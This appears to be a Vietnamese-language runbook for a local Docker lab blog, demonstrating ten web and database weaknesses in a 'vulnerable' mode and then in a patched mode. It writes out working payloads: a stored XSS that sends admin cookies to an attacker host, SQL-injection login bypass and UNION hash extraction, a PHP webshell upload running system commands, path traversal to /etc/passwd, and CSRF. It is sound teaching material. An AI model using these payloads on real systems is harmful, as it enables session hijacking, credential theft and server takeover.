# Hướng dẫn demo từng lỗ hổng (runbook bảo vệ)

Tài liệu này hướng dẫn tự demo 10 kịch bản web và 10 mục CSDL, mỗi mục theo khuôn: **mục tiêu → cách làm (chế độ có lỗi) → thấy gì → đối chiếu chế độ đã vá**. Mọi thao tác chỉ chạy trong lab cục bộ.

---

## 0. Chuẩn bị trước buổi demo

### 0.1. Khởi động lab

```bash
cd atud-blog
cp .env.example .env     # Windows: Copy-Item .env.example .env   (lần đầu)
docker compose up -d --build
curl http://localhost:8080/health      # mong đợi: {"status":"ok","database":"ok"}
```

- Blog: <http://localhost:8080/>
- Trang kẻ tấn công: <http://localhost:8088/>

### 0.2. Chuyển chế độ "có lỗi" ⟷ "đã vá"

Đây là thao tác dùng xuyên suốt. Chạy lại chỉ dịch vụ `app`, không mất dữ liệu.

> **Chọn shell:** cú pháp `APP_MODE=... docker ...` là của **bash (Git Bash/Linux/Mac)**. Trên **PowerShell** và **cmd** phải đặt biến môi trường theo kiểu riêng. Khuyến nghị: mở **Git Bash** ngay trong thư mục `atud-blog` (chuột phải → "Git Bash Here") để **mọi lệnh trong file này chạy nguyên văn**.

**Git Bash / Linux / Mac:**
```bash
APP_MODE=vulnerable docker compose up -d --force-recreate app   # CÓ LỖI
APP_MODE=fixed      docker compose up -d --force-recreate app   # ĐÃ VÁ
docker compose exec -T app printenv APP_MODE                    # kiểm tra
```

**PowerShell:**
```powershell
$env:APP_MODE="vulnerable"; docker compose up -d --force-recreate app   # CÓ LỖI
$env:APP_MODE="fixed";      docker compose up -d --force-recreate app   # ĐÃ VÁ
docker compose exec -T app printenv APP_MODE                            # kiểm tra
```

**cmd:**
```cmd
set APP_MODE=vulnerable&& docker compose up -d --force-recreate app
set APP_MODE=fixed&& docker compose up -d --force-recreate app
```

**Cách không phụ thuộc shell (chắc ăn nhất):** mở file `.env`, sửa dòng `APP_MODE=fixed` thành `APP_MODE=vulnerable` (hoặc ngược lại), lưu, rồi chạy:
```bash
docker compose up -d --force-recreate app
```

> Mẹo trình bày: với mỗi lỗ hổng, **tấn công ở chế độ có lỗi trước**, rồi chuyển sang đã vá và **lặp lại đúng thao tác đó** để cho thấy bị chặn.

### 0.3. Tài khoản lab

| Tài khoản | Mật khẩu | Vai trò |
|---|---|---|
| `admin` | `Admin@Lab#2026` | Quản trị |
| `bien`, `minh`, `ngoc` | `Ten@Lab#2026` (vd `Bien@Lab#2026`) | Tác giả |
| `lan` | `Lan@Lab#2026` | Độc giả |

### 0.4. Đặt lại dữ liệu sạch (khi cần)

**Cách NHANH (~1 giây) — khuyên dùng giữa các lần demo.** Chỉ nạp lại dữ liệu mẫu vào CSDL đang chạy, không dựng lại container:

```bash
bash scripts/reset-data.sh                                   # Git Bash / Linux / Mac
# PowerShell:
powershell -ExecutionPolicy Bypass -File scripts/reset-data.ps1
```

Đưa về mặc định: 5 bài viết, 3 bình luận, 5 tài khoản; quyền của `atud_app` được giữ nguyên. Script cũng xóa sạch `app/public/uploads` (gồm webshell từ kịch bản W6) và bảng `uploads` về mẫu.

**Cách ĐẦY ĐỦ (chậm, ~30–60s)** — chỉ cần khi đổi schema/cấu hình Docker hoặc muốn xóa luôn tệp tải lên:

```bash
docker compose down -v && docker compose up -d --build
```

### 0.5. Lưu ý khi gõ lệnh trên Windows

- **Dùng Git Bash cho phần dòng lệnh.** Các khối lệnh trong file này (nhất là Phần 2 — CSDL, dùng hàm `RUN(){ }` và `source .env`) là cú pháp bash, chỉ chạy trong **Git Bash**, không chạy trên PowerShell/cmd. Mở Git Bash trong thư mục `atud-blog`. Phần Web chủ yếu thao tác trên **trình duyệt** nên không phụ thuộc shell.
- Mật khẩu có ký tự `#` — luôn đặt trong **nháy đơn**: `-p'Admin@Lab#2026'`.
- Trong payload SQL injection, chuỗi `-- ` (hai gạch + **dấu cách**) là cú pháp chú thích MySQL; trên trình duyệt gõ bình thường, trên dòng lệnh nhớ giữ dấu cách.

---

## PHẦN 1 — AN TOÀN ỨNG DỤNG WEB

> Tất cả phần Web demo trực quan nhất bằng **trình duyệt**. Đặt `APP_MODE=vulnerable` trước khi bắt đầu phần này.

### W1 — Stored XSS → đánh cắp cookie → chiếm phiên

**Mục tiêu:** chèn mã lưu trong bình luận, đánh cắp cookie phiên của admin, rồi dùng cookie đó vào trang quản trị mà không cần mật khẩu.

**Cách làm:**
1. Đăng nhập `bien`, mở bài viết `http://localhost:8080/post?id=1`.
2. Ở ô bình luận, thử payload thường trước để cho thấy bộ lọc:
   `XIN<script>alert('x')</script>CHAO` → gửi → mở lại bài: chỉ còn chữ `XINCHAO` (thẻ `<script>` bị cắt).
3. Vượt bộ lọc bằng vector sự kiện, dán vào ô bình luận và gửi:
   ```html
   <img src=x onerror="new Image().src='http://localhost:8088/steal?c='+encodeURIComponent(document.cookie)">
   ```
4. Đóng vai nạn nhân: mở trình duyệt khác (hoặc cửa sổ ẩn danh), **đăng nhập `admin`**, rồi mở `http://localhost:8080/post?id=1`.
5. Xem cookie bị đánh cắp trong nhật ký máy tấn công:
   ```bash
   docker compose logs attacker | grep steal
   ```
   Sẽ thấy dòng chứa `ATUDBLOG_SID=...` của admin.
6. Chiếm phiên — dùng cookie đó truy cập trang quản trị, không cần mật khẩu:
   ```bash
   curl -s -H "Cookie: ATUDBLOG_SID=<mã_đánh_cắp>" http://localhost:8080/admin -o /dev/null -w '%{http_code}\n'   # 200
   ```

**Thấy gì:** mã chạy trong trình duyệt admin, cookie phiên bị gửi sang cổng 8088, và replay cookie vào được `/admin`.

**Sau khi vá** (`APP_MODE=fixed`): gửi lại đúng payload rồi mở bài — payload hiển thị thành **chữ** (`&lt;img …&gt;`), không chạy; cookie có cờ `HttpOnly` nên JavaScript không đọc được; nhật ký attacker không nhận thêm request.

---

### W2 — Reflected XSS (vượt bộ lọc)

**Mục tiêu:** chèn mã qua từ khóa tìm kiếm phản chiếu.

**Cách làm:** mở lần lượt hai URL:
- `http://localhost:8080/search?q=<script>alert('x')</script>` → bị lọc, không chạy.
- `http://localhost:8080/search?q=<img src=x onerror=alert('XSS')>` → hộp thoại `XSS` bật lên.

**Thấy gì:** payload `<img onerror>` phản chiếu vào HTML và thực thi.

**Sau khi vá:** cùng URL, từ khóa hiển thị thành chữ, không chạy.

---

### W3 — CSRF đổi email (tự gửi ngầm)

**Mục tiêu:** trang kẻ tấn công buộc nạn nhân đổi email mà không hề bấm nút.

**Cách làm:**
1. Đăng nhập `bien` tại `http://localhost:8080`, xem email hiện tại ở `http://localhost:8080/account`.
2. Mở `http://localhost:8088/` — trang tự gửi ngầm yêu cầu đổi email.
3. Quay lại `http://localhost:8080/account`.

**Thấy gì:** email của `bien` bị đổi sang `chiem-tai-khoan@evil.example` kèm thông báo "Đã cập nhật" — không cần mã CSRF.

**Sau khi vá:** mở lại `http://localhost:8088/` → yêu cầu thiếu mã CSRF bị từ chối (trang lỗi **403**), email không đổi.

---

### W4 — SQL Injection (vượt xác thực + trích hash)

**Mục tiêu:** đăng nhập không cần mật khẩu, và trích toàn bộ hash mật khẩu.

**Phần A — vượt xác thực đăng nhập:**
- Ở trang đăng nhập, ô **Tên đăng nhập** gõ: `admin'--` (có dấu cách cuối), **Mật khẩu** gõ bất kỳ → đăng nhập thẳng vào tài khoản `admin`.

**Phần B — trích hash qua ô tìm kiếm (UNION):** mở URL:
```
http://localhost:8080/search?q=' AND 1=0 UNION SELECT id, id, username, password_hash, password_legacy, 'published', created_at, username FROM users -- -
```

**Thấy gì:** kết quả tìm kiếm hiện 5 "bài viết" chính là 5 tài khoản, kèm **hash bcrypt** và **hash MD5** (bẻ được) của từng người; thông báo lỗi SQL cũng bị lộ.

**Sau khi vá:** đăng nhập `admin'--` bị từ chối ("Tên đăng nhập hoặc mật khẩu không đúng"); payload UNION bị chặn (tham số hóa + giới hạn độ dài → không lộ hash, không lỗi SQL).

---

### W5 — Vét cạn mật khẩu

**Mục tiêu:** thử mật khẩu liên tục khi không bị giới hạn.

**Cách làm:** ở trang đăng nhập, nhập `admin` với mật khẩu sai nhiều lần liên tiếp (6–7 lần).

**Thấy gì (có lỗi):** luôn báo "sai mật khẩu", không bao giờ bị khóa.

**Sau khi vá:** sau 5 lần sai (trong 15 phút), hiện "Tài khoản đang tạm khóa… thử lại sau 15 phút" (**HTTP 429**). Ngưỡng chỉnh trong `.env` (`LOGIN_MAX_FAILURES`, `LOGIN_WINDOW_MINUTES`, `LOGIN_LOCK_MINUTES`). Admin xem được ở `http://localhost:8080/admin/logs`.

---

### W6 — Tải tệp không giới hạn → chiếm máy chủ (RCE)

**Mục tiêu:** tải một webshell `.php` lên rồi chạy lệnh hệ điều hành tùy ý trên máy chủ.

**Cách làm (dòng lệnh, trực quan nhất):**
```bash
BASE=http://localhost:8080; JAR=$(mktemp)
# Đăng nhập (tài khoản bất kỳ đã đăng nhập đều tải tệp được):
curl -s -c "$JAR" --data "username=admin&password=Admin@Lab#2026" -o /dev/null "$BASE/login"
# Tải webshell lên:
printf '<?php system($_GET["cmd"]); ?>' > shell.php
curl -s -b "$JAR" -F "file=@shell.php;filename=shell.php" -F "is_public=1" -o /dev/null "$BASE/files/upload"
# Thực thi lệnh từ xa:
curl -s "$BASE/uploads/shell.php?cmd=id"
curl -s "$BASE/uploads/shell.php?cmd=whoami"
```
Hoặc dùng trình duyệt: đăng nhập → trang **Tệp** (`/files`) → tải `shell.php` → bấm **Mở trực tiếp** → thêm `?cmd=id` vào URL.

**Thấy gì (có lỗi):** lệnh chạy với quyền `www-data` (ví dụ `uid=33(www-data) gid=33(www-data)`) → máy chủ ứng dụng đã bị chiếm.

**Sau khi vá:** kiểm tra kiểu MIME thực tế theo danh sách trắng, đổi tên ngẫu nhiên, lưu ngoài webroot → tệp `.php` bị từ chối, `/uploads/shell.php` trả **404**, không thực thi được.

---

### W7 — Duyệt đường dẫn khi tải tệp

**Mục tiêu:** đọc tệp ngoài thư mục công khai bằng cách sửa tham số của một liên kết tải xuống có thật.

**Cách làm:**
1. Vào trang **Tệp** (`/files`), bấm **Tải xuống** ở một tệp — liên kết có dạng `http://localhost:8080/download?file=huong-dan-lab.txt` (tải đúng tệp, HTTP 200).
2. **Sửa tham số `file`** ngay trên URL đó để đi ngược ra ngoài thư mục tải lên:
   - `http://localhost:8080/download?file=../../storage/private/demo-secret.txt` → tải về file cấu hình nội bộ (mật khẩu DB, API key giả).
   - `http://localhost:8080/download?file=../../../../../../etc/passwd` → tải về file hệ thống `/etc/passwd`.

**Thấy gì:** đọc được tệp ngoài phạm vi cho phép — chỉ bằng việc đổi giá trị tham số trên một liên kết hợp lệ.

**Sau khi vá:** liên kết tải xuống dùng mã tệp (`?id=`), máy chủ chuẩn hóa `realpath` và giới hạn thư mục → mọi tham số `?file=../` bị từ chối (**400**).

---

## PHẦN 2 — AN TOÀN CƠ SỞ DỮ LIỆU

> Phần CSDL demo bằng dòng lệnh. Lấy mật khẩu root từ `.env`. Mở sẵn một shell và đặt biến:
> ```bash
> source atud-blog/.env   # hoặc xem MYSQL_ROOT_PASSWORD trong .env
> RUN(){ docker compose exec -T db sh -c "mysql -uroot -p\"\$MYSQL_ROOT_PASSWORD\" atud_blog $1"; }
> ```
> Điểm chốt xuyên suốt: **cấu hình đã vá áp dụng quyền tối thiểu** nên dù có lỗi cũng khó khai thác sâu.

### D1 — Mật khẩu mặc định/yếu
```bash
RUN '-e "SELECT user, host, plugin FROM mysql.user ORDER BY user;"'
RUN "-e \"SELECT COUNT(*) AS anonymous FROM mysql.user WHERE user='';\""
```
**Mong đợi:** `anonymous = 0`; tài khoản dùng `caching_sha2_password`. Mật khẩu người dùng blog băm bcrypt.

### D2 — SQL Injection tại DBMS
Đối chiếu truy vấn ghép chuỗi và tham số hóa:
```bash
RUN "-e \"SELECT id, username FROM users WHERE username = '' OR '1'='1' -- ' AND password_legacy=MD5('x');\""
```
**Mong đợi:** truy vấn ghép chuỗi trả về mọi tài khoản. Gắn với kịch bản W4 ở tầng ứng dụng.

### D3 — Đặc quyền quá mức
```bash
RUN "-e \"SHOW GRANTS FOR 'atud_app'@'%';\""
```
**Mong đợi:** chỉ `SELECT, INSERT, UPDATE, DELETE ON atud_blog.*` — không có quyền quản trị.

### D4 — Tính năng không cần thiết
```bash
RUN '-e "SHOW VARIABLES LIKE \"local_infile\";"'
```
**Mong đợi:** `local_infile = OFF`; tài khoản ứng dụng không có quyền `FILE`; cổng X Protocol (33060) không mở.

### D5 — Quản lý cấu hình sai
```bash
cat atud-blog/.gitignore | grep -E "\.env"      # .env bị loại khỏi Git
cat atud-blog/.dockerignore | grep -E "\.env"   # và khỏi Docker context
```
**Mong đợi:** bí mật nằm trong biến môi trường, `.env` không vào kho/ảnh.

### D6 — Tràn bộ đệm (kiểm tra giới hạn)
```bash
LONG=$(python -c "print('a'*5000)")
curl -s -G --data-urlencode "q=$LONG" -o /dev/null -w '%{http_code}\n' http://localhost:8080/search   # chế độ đã vá: 400
```
**Mong đợi (đã vá):** đầu vào quá dài trả **400**; MySQL giới hạn `max_allowed_packet`. Không khai thác tràn bộ đệm thật.

### D7 — Leo thang đặc quyền
Chứng minh tài khoản ứng dụng không làm được thao tác nguy hiểm:
```bash
APP(){ docker compose exec -T db sh -c "mysql -u\"\$DB_USER\" -p\"\$DB_PASSWORD\" atud_blog $1"; }
APP "-e \"DROP TABLE comments;\""                 # ERROR 1142: denied
APP "-e \"CREATE USER h@'%' IDENTIFIED BY 'x';\"" # ERROR 1227: denied
APP "-e \"SELECT LOAD_FILE('/etc/passwd');\""     # trả NULL (không có quyền FILE)
```
**Mong đợi:** mọi thao tác trên bị từ chối → bán kính thiệt hại bị giới hạn.

### D8 — Từ chối dịch vụ
```bash
RUN '-e "SHOW VARIABLES WHERE Variable_name IN (\"max_connections\",\"max_execution_time\");"'
```
**Mong đợi:** `max_connections=40`, `max_execution_time=2000` (ms) — giới hạn truy vấn/kết nối.

### D9 — DBMS chưa cập nhật
```bash
RUN '-N -e "SELECT VERSION();"'                  # 8.4.x
grep -i "^FROM" atud-blog/docker/mysql/Dockerfile # FROM mysql:8.4
```
**Mong đợi:** ghim `mysql:8.4` (bản LTS còn hỗ trợ), phiên bản tái lập được.

### D10 — Dữ liệu không mã hóa
```bash
RUN '-e "SELECT username, LEFT(password_hash,7) AS prefix, CHAR_LENGTH(password_hash) AS len FROM users LIMIT 3;"'
```
**Mong đợi:** `password_hash` bắt đầu `$2b$12$`, dài 60 (bcrypt); mã đặt lại lưu băm SHA-256.

---

## 3. Gợi ý thứ tự trình bày (≈ 15–20 phút)

1. Giới thiệu kiến trúc + bật/tắt chế độ (0.1–0.2).
2. Web: ưu tiên 3 kịch bản "lấy được tài sản thật" — **W1 (chiếm phiên), W4 (trích hash), W3 (CSRF)** — mỗi cái tấn công rồi chuyển "đã vá".
3. Lướt nhanh W2, W5–W7 (mỗi cái 1 thao tác).
4. CSDL: nhấn **D3 + D7** (quyền tối thiểu chặn leo thang) rồi lướt D1, D4, D9, D10.
5. Kết: bảng đối chiếu trước/sau khi vá.

> Trước khi vào phòng: chạy `docker compose down -v && docker compose up -d --build`, kiểm tra `/health`, mở sẵn các tab 8080 và 8088, và một shell đã đặt biến `RUN`/`APP`.
